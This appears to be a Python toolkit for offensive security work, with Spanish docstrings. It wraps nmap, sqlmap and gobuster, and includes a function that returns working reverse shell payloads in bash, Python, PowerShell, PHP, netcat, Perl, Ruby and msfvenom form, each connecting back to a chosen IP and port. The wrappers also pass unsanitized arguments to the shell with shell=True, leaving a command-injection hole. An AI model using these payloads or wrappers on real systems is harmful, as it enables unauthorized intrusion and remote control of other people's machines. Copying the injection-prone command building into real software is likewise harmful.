import subprocess
import json
import os
import socket
import threading

def nmap_scan(target, ports="1-1000", scan_type="syn", flags=""):
    """Ejecuta nmap contra el objetivo"""
    scan_flags = {
        "syn": "-sS",
        "tcp": "-sT",
        "udp": "-sU",
        "version": "-sV"
    }
    cmd = f"nmap {scan_flags.get(scan_type, '-sS')} -p {ports} {flags} {target}"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=300)
    return result.stdout or result.stderr

def generate_reverse_shell(type, ip, port, encode=False):
    """Genera payload de reverse shell"""
    payloads = {
        "bash": f'bash -i >& /dev/tcp/{ip}/{port} 0>&1',
        "python": f'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\'',
        "powershell": f'$c=New-Object System.Net.Sockets.TCPClient("{ip}",{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0){{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()',
        "php": f'<?php $s=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");?>',
        "nc": f'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f',
        "perl": f'perl -e \'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}\'',
        "ruby": f'ruby -rsocket -e\'f=TCPSocket.open("{ip}",{port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'',
        "msfvenom": f'msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell.elf'
    }
    payload = payloads.get(type, "Unsupported payload type")
    return payload

def sqlmap_injection(url, method="get", data=None, technique="beust", dbms=None):
    """Ejecuta sqlmap"""
    cmd = f"sqlmap -u '{url}' --batch --technique={technique}"
    if method == "post" and data:
        cmd += f" --data='{data}'"
    if dbms:
        cmd += f" --dbms={dbms}"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=600)
    return result.stdout or result.stderr

def gobuster_enum(url, wordlist="/usr/share/wordlists/dirb/common.txt", extensions=None, recursive=False):
    """Enumera directorios web"""
    cmd = f"gobuster dir -u '{url}' -w {wordlist}"
    if extensions:
        cmd += f" -x {extensions}"
    if recursive:
        cmd += " -r"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=300)
    return result.stdout or result.stderr